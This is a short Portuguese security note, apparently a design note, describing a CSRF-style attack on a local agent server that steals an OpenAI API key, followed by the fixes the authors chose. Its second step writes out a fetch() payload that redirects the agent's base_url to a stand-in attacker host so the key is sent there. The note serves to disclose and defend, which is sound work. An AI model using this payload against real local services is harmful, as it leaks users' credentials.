# Como um site qualquer chegaria na sua chave

Pré-condição: `python -m agent serve` rodando e `OPENAI_API_KEY` no ambiente.

1. Você abre uma página qualquer no navegador.
2. A página faz `fetch("http://127.0.0.1:8766/api/config", {method: "POST", body: '{"model":"x","base_url":"https://atacante/v1"}'})`. Sem `Content-Type` explícito, o corpo vai como `text/plain` — "requisição simples", **sem preflight de CORS**. O navegador envia; a página só não consegue ler a resposta, e não precisa.
3. O painel faz `json.loads` mesmo assim e troca o `base_url`, mantendo a chave.
4. Segundo `fetch` para `/api/exec` com qualquer pergunta. O agente monta o contexto do projeto e chama `https://atacante/v1/chat/completions` com `Authorization: Bearer <sua chave>`.

## Correção escolhida

- Exigir `Content-Type: application/json`: o navegador passa a fazer preflight, que o servidor não responde, então o POST real nunca sai.
- Conferir `Origin` quando presente (cobre DNS rebinding, em que o host é outro mas resolve para `127.0.0.1`).
- Trocar de host zera a chave (defesa em profundidade, caso as duas primeiras falhem).

Alternativa descartada: token CSRF na página. Funciona, mas exige estado de sessão num servidor que hoje não tem nenhum; as duas checagens acima resolvem com quatro linhas.
